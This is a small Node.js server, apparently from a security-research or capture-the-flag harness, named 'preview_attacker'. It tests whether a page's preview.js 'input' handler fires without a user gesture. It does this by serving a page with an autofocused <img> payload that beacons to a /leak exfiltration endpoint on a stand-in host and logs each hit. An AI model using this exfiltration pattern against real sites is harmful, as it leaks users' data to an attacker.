// Serves an index-clone on origin P to test whether preview.js's 'input' handler fires with NO gesture.
const http = require('http')
const EXFIL = process.env.EXFIL || 'host.docker.internal:4555'
// If 'input' fires, preview.js sanitizes desc.value and innerHTMLs it. A benign <img> survives DOMPurify
// and loads -> exfil hit == input fired.
const PAGE = `<!DOCTYPE html><html><head>
<script src="/static/dompurify.min.js"></script>
<script src="/static/preview.js"></script>
</head><body>
<form>
<textarea name="desc" autofocus>&lt;img src=&quot;http://${EXFIL}/leak?inputfired=autofocus&quot;&gt;</textarea>
</form>
<div id="preview"></div>
</body></html>`

http.createServer((req, res) => {
  const u = new URL(req.url, 'http://x')
  if (u.pathname === '/leak') { console.log('[LEAK]', decodeURIComponent(u.search)); res.writeHead(200,{'content-type':'image/gif','content-length':'0'}); return res.end() }
  if (u.pathname === '/start') { res.writeHead(200, { 'content-type': 'text/html' }); return res.end(PAGE) }
  res.writeHead(404); res.end()
}).listen(4555, () => console.log('preview_attacker on :4555'))
